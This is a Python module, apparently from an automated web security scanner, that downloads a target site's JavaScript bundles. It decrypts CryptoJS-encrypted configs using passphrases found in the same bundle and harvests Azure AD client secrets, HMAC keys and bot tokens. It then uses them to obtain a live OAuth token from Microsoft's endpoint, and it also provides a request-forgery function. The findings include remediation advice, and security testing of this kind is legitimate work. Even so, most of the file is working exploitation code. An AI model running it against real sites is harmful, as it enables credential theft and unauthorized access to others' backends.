"""
Client-Side Encryption Collapse Analyzer

Detects and exploits the attack chain:

  JS bundle
    → atob(val) decodes passphrase
    → CryptoJS.AES.decrypt(encObj, passphrase) decrypts config
    → 55+ configuration properties exposed
      → Azure AD client_secret  → OAuth client_credentials flow
      → RSA public key          → Forge any encrypted /enc/ API request
      → HMAC key                → Sign arbitrary backend payloads
      → Direct Line token       → Production chatbot access
    → client_credentials request to Microsoft OAuth endpoint
    → Valid JWT with high-privilege role (AllAccess, etc.)
    → Full authenticated backend access — no user interaction

Also detects:
  - Hardcoded secrets in plain JS (without CryptoJS)
  - Hybrid encryption schemes (AES-256-CBC + RSA-OAEP)
  - Request forgery via replicated encryption module

Usage:
    analyzer = JSAnalyzer(http_client=client)
    result   = await analyzer.analyze("https://target.com")
    # result.findings     — structured finding dicts for auto_scanner
    # result.secrets      — extracted credentials
    # result.azure_tokens — confirmed OAuth tokens
"""

import asyncio
import base64
import json
import logging
import re
from dataclasses import dataclass, field
from typing import Dict, List, Optional
from urllib.parse import urljoin, urlparse

logger = logging.getLogger(__name__)

# ── Optional crypto dependency ─────────────────────────────────────────────────
try:
    from Crypto.Cipher import AES as _AES, PKCS1_OAEP as _PKCS1_OAEP
    from Crypto.PublicKey import RSA as _RSA
    from Crypto.Hash import MD5 as _MD5, SHA512 as _SHA512, SHA256 as _SHA256
    from Crypto.Util.Padding import pad as _pad
    CRYPTO_AVAILABLE = True
except ImportError:
    CRYPTO_AVAILABLE = False
    logger.warning(
        "pycryptodome not installed — CryptoJS decryption and request forgery disabled. "
        "Run: pip install pycryptodome"
    )


# ── Data classes ───────────────────────────────────────────────────────────────

@dataclass
class ExtractedSecret:
    key_name: str
    value: str
    secret_type: str       # azure_client_secret | azure_client_id | azure_tenant_id |
                           # hmac_key | rsa_public_key | direct_line_token | api_key | ...
    source_file: str
    confidence: str        # high | medium | low
    severity: str          # critical | high | medium | low


@dataclass
class EncryptedConfigResult:
    passphrase: str
    ciphertext_preview: str   # first 100 chars only
    decrypted_json: dict
    source_file: str
    properties_found: int


@dataclass
class EncryptionScheme:
    algorithm: str            # AES-256-CBC+RSA-OAEP
    rsa_public_key_pem: str
    hash_algorithm: str       # SHA-512 | SHA-256
    aes_key_size: int         # 32 = 256-bit
    source_file: str


@dataclass
class AzureTokenResult:
    client_id: str
    tenant_id: str
    token_endpoint: str
    access_token_preview: Optional[str]   # first 80 chars — never log full token
    token_type: Optional[str]
    expires_in: Optional[int]
    roles: List[str]
    scopes: List[str]
    success: bool
    error: Optional[str]


@dataclass
class JSAnalysisResult:
    url: str
    js_files_analyzed: int = 0
    encrypted_configs: List[EncryptedConfigResult] = field(default_factory=list)
    secrets: List[ExtractedSecret] = field(default_factory=list)
    encryption_schemes: List[EncryptionScheme] = field(default_factory=list)
    azure_tokens: List[AzureTokenResult] = field(default_factory=list)
    findings: List[dict] = field(default_factory=list)

    # Populated when client_credentials succeeds — consumed by auto_scanner
    extracted_client_id: Optional[str] = None
    extracted_client_secret: Optional[str] = None
    extracted_tenant_id: Optional[str] = None


# ── CryptoJS EVP_BytesToKey key derivation ────────────────────────────────────

def _evp_bytes_to_key(password: bytes, salt: bytes,
                      key_len: int = 32, iv_len: int = 16):
    """
    OpenSSL EVP_BytesToKey — exactly what CryptoJS uses to derive AES key+IV
    from a passphrase.  MD5, 1 iteration.
    """
    d, d_i = b"", b""
    while len(d) < key_len + iv_len:
        m = _MD5.new()
        m.update(d_i + password + salt)
        d_i = m.digest()
        d += d_i
    return d[:key_len], d[key_len:key_len + iv_len]


def _cryptojs_aes_decrypt(passphrase: str, ciphertext_b64: str) -> Optional[str]:
    """
    Decrypt a CryptoJS.AES.encrypt() ciphertext.

    CryptoJS format (when passphrase-based):
        base64( b"Salted__" + salt[8 bytes] + AES-CBC-ciphertext )

    Key derivation: EVP_BytesToKey(MD5, 1 iter, passphrase, salt) → key[32] + iv[16]
    """
    if not CRYPTO_AVAILABLE:
        return None
    try:
        raw = base64.b64decode(ciphertext_b64)
        if raw[:8] == b"Salted__":
            salt = raw[8:16]
            ct   = raw[16:]
            key, iv = _evp_bytes_to_key(passphrase.encode("utf-8"), salt)
        else:
            # Some apps omit the salt — try zero IV
            ct  = raw
            key = passphrase.encode("utf-8")[:32].ljust(32, b"\x00")
            iv  = b"\x00" * 16

        cipher    = _AES.new(key, _AES.MODE_CBC, iv)
        decrypted = cipher.decrypt(ct)

        # Remove PKCS7 padding
        pad_len = decrypted[-1]
        if not 1 <= pad_len <= 16:
            return None
        return decrypted[:-pad_len].decode("utf-8")

    except Exception as exc:
        logger.debug(f"CryptoJS decrypt failed: {exc}")
        return None


# ── Main analyzer ──────────────────────────────────────────────────────────────

class JSAnalyzer:
    """
    Client-side encryption collapse detector.

    Downloads all JS bundles from a target page, searches for:
      1. atob() passphrases + CryptoJS.AES.decrypt() calls
      2. Hardcoded Azure AD / HMAC / RSA / Direct Line secrets
      3. RSA public keys used for hybrid encryption
    Then:
      4. Decrypts CryptoJS-protected config objects
      5. Extracts Azure AD client_id / client_secret / tenant_id
      6. Tests OAuth client_credentials flow with extracted secrets
      7. Returns structured findings + credentials for auto_scanner
    """

    MAX_JS_SIZE   = 5 * 1024 * 1024   # 5 MB per file
    ANALYSIS_CAP  = 2 * 1024 * 1024   # analyse first 2 MB of oversized files
    MAX_JS_FILES  = 25

    # ── Regex patterns ─────────────────────────────────────────────────────────

    # var/let/const x = atob("...")
    _ATOB_VAR_RE = re.compile(
        r'(?:var|let|const)\s+(\w+)\s*=\s*atob\s*\(\s*["\']([A-Za-z0-9+/=]{8,})["\']',
        re.MULTILINE,
    )

    # standalone atob("...") — passphrase candidate
    _ATOB_RE = re.compile(
        r'\batob\s*\(\s*["\']([A-Za-z0-9+/=]{8,})["\']',
        re.MULTILINE,
    )

    # CryptoJS.AES.decrypt(encVar, keyVar)
    _CRYPTOJS_RE = re.compile(
        r'CryptoJS\.AES\.decrypt\s*\(\s*(\w+)\s*,\s*(\w+)\s*\)',
        re.MULTILINE,
    )

    # CryptoJS.AES.decrypt(encVar, "literal_key")
    _CRYPTOJS_LITERAL_RE = re.compile(
        r'CryptoJS\.AES\.decrypt\s*\(\s*(\w+)\s*,\s*["\']([^"\']{4,})["\']',
        re.MULTILINE,
    )

    # RSA PEM block (inline)
    _RSA_PEM_RE = re.compile(
        r'-----BEGIN (?:RSA )?PUBLIC KEY-----[\s\S]+?-----END (?:RSA )?PUBLIC KEY-----',
        re.MULTILINE,
    )

    # RSA PEM in JS string (escaped \n)
    _RSA_PEM_JS_RE = re.compile(
        r'["\']-----BEGIN (?:RSA )?PUBLIC KEY-----[^"\']+-----END (?:RSA )?PUBLIC KEY-----["\']',
        re.MULTILINE,
    )

    # Plain-text secrets (no decryption needed)
    _PLAIN_SECRETS = [
        # Azure AD
        (r'"client_secret"\s*:\s*"([^"]{8,})"',                         "azure_client_secret", "critical"),
        (r"clientSecret\s*[=:]\s*['\"]([A-Za-z0-9\-_.~@]{8,})['\"]",   "azure_client_secret", "critical"),
        (r'"client_id"\s*:\s*"([0-9a-f\-]{32,})"',                      "azure_client_id",     "high"),
        (r'"tenant_id"\s*:\s*"([0-9a-f\-]{32,})"',                      "azure_tenant_id",     "high"),
        (r'"tenantId"\s*:\s*"([0-9a-f\-]{32,})"',                       "azure_tenant_id",     "high"),
        # HMAC / signing
        (r'hmacKey\s*[=:]\s*["\']([A-Za-z0-9+/=]{16,})["\']',          "hmac_key",            "critical"),
        (r'signingKey\s*[=:]\s*["\']([A-Za-z0-9+/=]{16,})["\']',       "signing_key",         "critical"),
        # Direct Line (Azure Bot)
        (r'directLineToken\s*[=:]\s*["\']([A-Za-z0-9\-_.]{20,})["\']', "direct_line_token",   "critical"),
        (r'"directLine"\s*:\s*\{[^}]*"token"\s*:\s*"([^"]{20,})"',     "direct_line_token",   "critical"),
        # RSA private key
        (r'-----BEGIN (?:RSA )?PRIVATE KEY-----',                        "rsa_private_key",     "critical"),
    ]

    # Keys to look for inside a decrypted JSON config
    _CONFIG_SECRET_PATTERNS = [
        (r'client[_-]?secret',   "azure_client_secret", "critical"),
        (r'client[_-]?id',       "azure_client_id",     "high"),
        (r'tenant[_-]?id',       "azure_tenant_id",     "high"),
        (r'hmac[_-]?key',        "hmac_key",            "critical"),
        (r'signing[_-]?key',     "signing_key",         "critical"),
        (r'api[_-]?key',         "api_key",             "high"),
        (r'secret[_-]?key',      "secret_key",          "critical"),
        (r'direct[_-]?line',     "direct_line_token",   "critical"),
        (r'access[_-]?token',    "access_token",        "high"),
        (r'private[_-]?key',     "private_key",         "critical"),
        (r'passphrase',          "passphrase",          "high"),
        (r'encryption[_-]?key',  "encryption_key",      "critical"),
        (r'rsa[_-]?key',         "rsa_key",             "high"),
    ]

    _PLACEHOLDER_VALUES = {
        "null", "none", "undefined", "your-secret", "xxx",
        "placeholder", "changeme", "example", "<secret>", "",
    }

    # ── Constructor ────────────────────────────────────────────────────────────

    def __init__(self, http_client=None):
        self.http_client = http_client

    # ── Public API ─────────────────────────────────────────────────────────────

    async def analyze(self, url: str) -> JSAnalysisResult:
        """
        Full pipeline: fetch → detect → decrypt → extract → test OAuth.
        """
        result = JSAnalysisResult(url=url)

        try:
            script_urls = await self._fetch_script_urls(url)
            logger.info(f"JSAnalyzer: {len(script_urls)} script URLs at {url}")

            all_secrets: List[ExtractedSecret]          = []
            all_configs: List[EncryptedConfigResult]    = []
            all_schemes: List[EncryptionScheme]         = []

            for script_url in script_urls[:self.MAX_JS_FILES]:
                try:
                    js = await self._fetch_js(script_url)
                    if not js:
                        continue

                    result.js_files_analyzed += 1

                    # 1 — plain hardcoded secrets (no crypto needed)
                    all_secrets.extend(self._find_plain_secrets(js, script_url))

                    # 2 — CryptoJS encrypted configs
                    configs = self._find_and_decrypt_cryptojs(js, script_url)
                    all_configs.extend(configs)

                    # 3 — RSA public keys / hybrid encryption
                    all_schemes.extend(self._find_encryption_schemes(js, script_url))

                    # 4 — extract secrets from every decrypted config
                    for cfg in configs:
                        all_secrets.extend(
                            self._extract_secrets_from_config(cfg.decrypted_json, script_url)
                        )

                except Exception as exc:
                    logger.debug(f"JS analysis error for {script_url}: {exc}")

            result.secrets          = all_secrets
            result.encrypted_configs = all_configs
            result.encryption_schemes = all_schemes

            # 5 — Build findings
            result.findings = self._build_findings(all_secrets, all_configs, all_schemes)

            # 6 — Test Azure AD client_credentials if we have the full set
            client_id     = self._secret_value(all_secrets, "azure_client_id")
            client_secret = self._secret_value(all_secrets, "azure_client_secret")
            tenant_id     = self._secret_value(all_secrets, "azure_tenant_id")

            if client_id and client_secret and tenant_id:
                token = await self._test_client_credentials(client_id, client_secret, tenant_id)
                result.azure_tokens.append(token)

                if token.success:
                    result.extracted_client_id     = client_id
                    result.extracted_client_secret = client_secret
                    result.extracted_tenant_id     = tenant_id
                    result.findings.append({
                        "type":     "azure_ad_client_credentials_compromised",
                        "severity": "critical",
                        "message": (
                            f"Azure AD client_credentials OAuth flow CONFIRMED using credentials "
                            f"extracted from the JavaScript bundle. "
                            f"Received a valid JWT (roles: {token.roles or 'none detected'}). "
                            f"Endpoint: {token.token_endpoint}"
                        ),
                        "client_id":      client_id,
                        "tenant_id":      tenant_id,
                        "token_endpoint": token.token_endpoint,
                        "roles":          token.roles,
                        "scopes":         token.scopes,
                        "expires_in":     token.expires_in,
                        "recommendation": (
                            "1. Rotate the Azure AD client_secret immediately. "
                            "2. Audit all API calls made with this app registration. "
                            "3. Never embed server-side credentials in client bundles. "
                            "4. Use server-side token acquisition only (e.g., managed identity)."
                        ),
                    })

        except Exception as exc:
            logger.error(f"JSAnalyzer.analyze() failed for {url}: {exc}")

        return result

    def forge_encrypted_request(self, plaintext: dict,
                                scheme: EncryptionScheme) -> Optional[dict]:
        """
        Forge a request in the hybrid encryption format:
            { "key": base64(RSA-OAEP(AES_key+IV)), "body": hex(AES-CBC(plaintext)) }

        Requires pycryptodome.
        """
        if not CRYPTO_AVAILABLE:
            logger.warning("pycryptodome required for request forgery — pip install pycryptodome")
            return None
        try:
            import os

            aes_key = os.urandom(scheme.aes_key_size)
            iv      = os.urandom(16)

            # AES-256-CBC body encryption
            cipher_aes     = _AES.new(aes_key, _AES.MODE_CBC, iv)
            body_bytes     = json.dumps(plaintext).encode("utf-8")
            encrypted_body = cipher_aes.encrypt(_pad(body_bytes, 16))

            # RSA-OAEP key wrapping
            rsa_key    = _RSA.import_key(scheme.rsa_public_key_pem)
            hash_algo  = _SHA512 if scheme.hash_algorithm == "SHA-512" else _SHA256
            cipher_rsa = _PKCS1_OAEP.new(rsa_key, hashAlgo=hash_algo)
            enc_key    = cipher_rsa.encrypt(aes_key + iv)

            return {
                "key":  base64.b64encode(enc_key).decode("utf-8"),
                "body": encrypted_body.hex(),
            }
        except Exception as exc:
            logger.error(f"forge_encrypted_request failed: {exc}")
            return None

    # ── Internal: fetching ─────────────────────────────────────────────────────

    async def _fetch_script_urls(self, url: str) -> List[str]:
        """Fetch target HTML and extract all <script src="..."> URLs."""
        try:
            html = await self._get(url)
            if not html:
                return []

            base = f"{urlparse(url).scheme}://{urlparse(url).netloc}"
            script_re = re.compile(
                r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']',
                re.IGNORECASE,
            )

            priority, other = [], []
            for m in script_re.findall(html):
                if m.startswith("http"):
                    full = m
                elif m.startswith("//"):
                    full = "https:" + m
                elif m.startswith("/"):
                    full = base + m
                else:
                    full = urljoin(url, m)

                name = full.lower()
                if any(k in name for k in ("main", "app", "bundle", "index", "vendor", "chunk")):
                    priority.append(full)
                else:
                    other.append(full)

            return priority + other

        except Exception as exc:
            logger.debug(f"_fetch_script_urls failed: {exc}")
            return []

    async def _fetch_js(self, url: str) -> Optional[str]:
        """Download a JS bundle, respecting size cap."""
        try:
            content = await self._get(url, raw=True)
            if content is None:
                return None
            if isinstance(content, bytes):
                if len(content) > self.MAX_JS_SIZE:
                    content = content[:self.ANALYSIS_CAP]
                return content.decode("utf-8", errors="replace")
            if len(content) > self.ANALYSIS_CAP:
                content = content[:self.ANALYSIS_CAP]
            return content
        except Exception as exc:
            logger.debug(f"_fetch_js failed for {url}: {exc}")
            return None

    async def _get(self, url: str, raw: bool = False):
        """HTTP GET via shared http_client or fallback httpx."""
        try:
            if self.http_client:
                resp = await self.http_client.get(url)
                body = getattr(resp, "body", None) or getattr(resp, "text", None) or str(resp)
                if raw:
                    return body.encode("utf-8") if isinstance(body, str) else body
                return body if isinstance(body, str) else body.decode("utf-8", errors="replace")
            else:
                import httpx
                async with httpx.AsyncClient(
                    timeout=60, follow_redirects=True,
                    verify=False, headers={"User-Agent": "Mozilla/5.0"},
                ) as client:
                    resp = await client.get(url)
                    return resp.content if raw else resp.text
        except Exception as exc:
            logger.debug(f"HTTP GET failed for {url}: {exc}")
            return None

    # ── Internal: analysis ─────────────────────────────────────────────────────

    def _find_plain_secrets(self, js: str, source: str) -> List[ExtractedSecret]:
        """Find secrets hardcoded in plain JS (no decryption needed)."""
        secrets = []
        for pattern, secret_type, severity in self._PLAIN_SECRETS:
            for m in re.finditer(pattern, js, re.IGNORECASE | re.MULTILINE):
                value = m.group(1) if m.lastindex and m.lastindex >= 1 else m.group(0)
                if value.lower().strip() in self._PLACEHOLDER_VALUES:
                    continue
                if len(value) < 4:
                    continue
                secrets.append(ExtractedSecret(
                    key_name=secret_type.replace("_", " ").title(),
                    value=value[:300],
                    secret_type=secret_type,
                    source_file=source,
                    confidence="high",
                    severity=severity,
                ))
        return secrets

    def _find_and_decrypt_cryptojs(self, js: str,
                                   source: str) -> List[EncryptedConfigResult]:
        """
        Find atob(passphrase) + CryptoJS.AES.decrypt(encObj, passphrase) patterns
        and attempt to decrypt every matched ciphertext.
        """
        results: List[EncryptedConfigResult] = []

        if "CryptoJS" not in js:
            return results

        # Build {var_name: decoded_value} from atob() calls
        atob_map: Dict[str, str] = {}
        for m in self._ATOB_VAR_RE.finditer(js):
            var_name, b64 = m.group(1), m.group(2)
            try:
                atob_map[var_name] = base64.b64decode(b64).decode("utf-8", errors="replace")
            except Exception:
                pass

        # Also add anonymous atob values as candidates
        for m in self._ATOB_RE.finditer(js):
            b64 = m.group(1)
            try:
                decoded = base64.b64decode(b64).decode("utf-8", errors="replace")
                if 6 <= len(decoded) <= 500:
                    atob_map[f"_anon_{b64[:12]}"] = decoded
            except Exception:
                pass

        if not atob_map:
            return results

        def _try_decrypt(enc_var: str, passphrase: str) -> None:
            """Find the ciphertext for enc_var and try to decrypt it."""
            # Look for: var encVar = "base64..."  or  encVar: "base64..."
            patterns = [
                rf'(?:var|let|const)\s+{re.escape(enc_var)}\s*=\s*["\']([A-Za-z0-9+/=]{{30,}})["\']',
                rf'{re.escape(enc_var)}\s*:\s*["\']([A-Za-z0-9+/=]{{30,}})["\']',
            ]
            for pat in patterns:
                for em in re.finditer(pat, js, re.MULTILINE):
                    ct_b64 = em.group(1)
                    plaintext = _cryptojs_aes_decrypt(passphrase, ct_b64)
                    if not plaintext:
                        continue
                    try:
                        cfg = json.loads(plaintext)
                    except json.JSONDecodeError:
                        cfg = {"_raw": plaintext[:4000]}
                    results.append(EncryptedConfigResult(
                        passphrase=passphrase,
                        ciphertext_preview=ct_b64[:80] + "...",
                        decrypted_json=cfg,
                        source_file=source,
                        properties_found=len(cfg) if isinstance(cfg, dict) else 1,
                    ))
                    logger.info(
                        f"CryptoJS decrypt SUCCESS ({len(cfg) if isinstance(cfg, dict) else 1} "
                        f"properties) in {source}"
                    )

        # CryptoJS.AES.decrypt(encVar, keyVar)
        for m in self._CRYPTOJS_RE.finditer(js):
            enc_var, key_var = m.group(1), m.group(2)
            if key_var in atob_map:
                _try_decrypt(enc_var, atob_map[key_var])

        # CryptoJS.AES.decrypt(encVar, "literal_passphrase")
        for m in self._CRYPTOJS_LITERAL_RE.finditer(js):
            enc_var, passphrase = m.group(1), m.group(2)
            _try_decrypt(enc_var, passphrase)

        return results

    def _find_encryption_schemes(self, js: str,
                                  source: str) -> List[EncryptionScheme]:
        """Find RSA public keys and characterise the hybrid encryption scheme."""
        schemes: List[EncryptionScheme] = []

        def _add(pem: str, context: str) -> None:
            hash_algo = (
                "SHA-512"
                if ("SHA-512" in context or "sha512" in context.lower())
                else "SHA-256"
            )
            schemes.append(EncryptionScheme(
                algorithm="AES-256-CBC+RSA-OAEP",
                rsa_public_key_pem=pem,
                hash_algorithm=hash_algo,
                aes_key_size=32,
                source_file=source,
            ))
            logger.info(f"RSA public key found in {source}")

        for m in self._RSA_PEM_RE.finditer(js):
            ctx = js[max(0, m.start() - 500): m.end() + 500]
            _add(m.group(0), ctx)

        for m in self._RSA_PEM_JS_RE.finditer(js):
            raw = m.group(0).strip("\"'").replace("\\n", "\n")
            if "BEGIN PUBLIC KEY" in raw:
                ctx = js[max(0, m.start() - 500): m.end() + 500]
                _add(raw, ctx)

        return schemes

    def _extract_secrets_from_config(self, config: dict,
                                     source: str) -> List[ExtractedSecret]:
        """Recursively extract known secret keys from a decrypted config dict."""
        secrets: List[ExtractedSecret] = []
        if not isinstance(config, dict):
            return secrets

        def _walk(node: dict, depth: int = 0) -> None:
            if depth > 8:
                return
            for k, v in node.items():
                if isinstance(v, dict):
                    _walk(v, depth + 1)
                elif isinstance(v, str) and v:
                    k_norm = k.lower().replace("-", "_").replace(" ", "_")
                    for pat, secret_type, severity in self._CONFIG_SECRET_PATTERNS:
                        if re.search(pat, k_norm, re.IGNORECASE):
                            if v.lower().strip() in self._PLACEHOLDER_VALUES:
                                break
                            if len(v) < 4:
                                break
                            secrets.append(ExtractedSecret(
                                key_name=k,
                                value=v[:300],
                                secret_type=secret_type,
                                source_file=source,
                                confidence="high",
                                severity=severity,
                            ))
                            break

        _walk(config)
        return secrets

    # ── Internal: OAuth test ───────────────────────────────────────────────────

    async def _test_client_credentials(
        self, client_id: str, client_secret: str, tenant_id: str
    ) -> AzureTokenResult:
        """
        POST to Microsoft's token endpoint with grant_type=client_credentials.
        Tests whether the extracted credentials actually work.
        """
        endpoint = (
            f"https://login.microsoftonline.com/{tenant_id}/oauth2/v2.0/token"
        )
        try:
            import httpx
            async with httpx.AsyncClient(timeout=30, verify=False) as client:
                resp = await client.post(endpoint, data={
                    "grant_type":    "client_credentials",
                    "client_id":     client_id,
                    "client_secret": client_secret,
                    "scope":         "https://graph.microsoft.com/.default",
                })

            if resp.status_code == 200:
                data         = resp.json()
                access_token = data.get("access_token", "")
                roles, scopes = [], []

                if access_token:
                    try:
                        payload_b64 = access_token.split(".")[1]
                        payload_b64 += "=" * (-len(payload_b64) % 4)
                        payload = json.loads(base64.b64decode(payload_b64))
                        roles  = payload.get("roles", [])
                        scopes = payload.get("scp", "").split() if payload.get("scp") else []
                    except Exception:
                        pass

                logger.warning(
                    f"[CRITICAL] Azure AD client_credentials SUCCEEDED: "
                    f"client_id={client_id} tenant={tenant_id} roles={roles}"
                )
                return AzureTokenResult(
                    client_id=client_id,
                    tenant_id=tenant_id,
                    token_endpoint=endpoint,
                    access_token_preview=access_token[:80] + "..." if access_token else None,
                    token_type=data.get("token_type"),
                    expires_in=data.get("expires_in"),
                    roles=roles,
                    scopes=scopes,
                    success=True,
                    error=None,
                )
            else:
                err = {}
                try:
                    err = resp.json()
                except Exception:
                    pass
                return AzureTokenResult(
                    client_id=client_id, tenant_id=tenant_id,
                    token_endpoint=endpoint,
                    access_token_preview=None, token_type=None, expires_in=None,
                    roles=[], scopes=[],
                    success=False,
                    error=err.get("error_description", f"HTTP {resp.status_code}"),
                )

        except Exception as exc:
            return AzureTokenResult(
                client_id=client_id, tenant_id=tenant_id,
                token_endpoint=endpoint,
                access_token_preview=None, token_type=None, expires_in=None,
                roles=[], scopes=[],
                success=False,
                error=str(exc),
            )

    # ── Internal: findings builder ─────────────────────────────────────────────

    def _build_findings(
        self,
        secrets: List[ExtractedSecret],
        configs: List[EncryptedConfigResult],
        schemes: List[EncryptionScheme],
    ) -> List[dict]:
        findings: List[dict] = []

        # CryptoJS encryption collapse
        for cfg in configs:
            findings.append({
                "type":             "client_side_encryption_collapse",
                "severity":         "critical",
                "message": (
                    f"CryptoJS AES-encrypted config successfully decrypted using passphrase "
                    f"found in the same JavaScript bundle. "
                    f"{cfg.properties_found} configuration properties exposed. "
                    f"Source: {cfg.source_file}"
                ),
                "properties_found": cfg.properties_found,
                "passphrase_len":   len(cfg.passphrase),
                "source_file":      cfg.source_file,
                "recommendation": (
                    "Server-side secrets must never appear in client-side code. "
                    "Embedding the decryption key in the same bundle provides zero security — "
                    "it is functionally equivalent to no encryption at all."
                ),
            })

        # Per-secret findings (one per unique type, highest-severity first)
        emitted: set = set()
        for secret in sorted(secrets, key=lambda s: s.severity):
            if secret.secret_type in emitted:
                continue
            emitted.add(secret.secret_type)
            findings.append({
                "type":        f"exposed_{secret.secret_type}",
                "severity":    secret.severity,
                "message": (
                    f"{secret.key_name} found in JavaScript bundle. "
                    f"This credential is publicly accessible to anyone who downloads the page. "
                    f"Source: {secret.source_file}"
                ),
                "secret_type": secret.secret_type,
                "key_name":    secret.key_name,
                "source_file": secret.source_file,
                "recommendation": (
                    f"Rotate this credential immediately. "
                    f"Move all server-side secrets to environment variables "
                    f"accessible only by your backend."
                ),
            })

        # Hybrid encryption scheme (request forgery possible)
        for scheme in schemes:
            findings.append({
                "type":           "client_side_hybrid_encryption_forgeable",
                "severity":       "high",
                "message": (
                    f"RSA public key ({scheme.algorithm}, {scheme.hash_algorithm}) found "
                    f"in JavaScript bundle. Any attacker can replicate the encryption module "
                    f"and forge arbitrary requests the server will accept. "
                    f"Source: {scheme.source_file}"
                ),
                "algorithm":      scheme.algorithm,
                "hash_algorithm": scheme.hash_algorithm,
                "source_file":    scheme.source_file,
                "recommendation": (
                    "Client-side encryption using a server-owned public key provides no "
                    "authorization guarantee — any client can encrypt arbitrary payloads. "
                    "Authorization must be enforced server-side independently of encryption."
                ),
            })

        return findings

    # ── Helpers ────────────────────────────────────────────────────────────────

    def _secret_value(self, secrets: List[ExtractedSecret],
                      secret_type: str) -> Optional[str]:
        for s in secrets:
            if s.secret_type == secret_type:
                return s.value
        return None
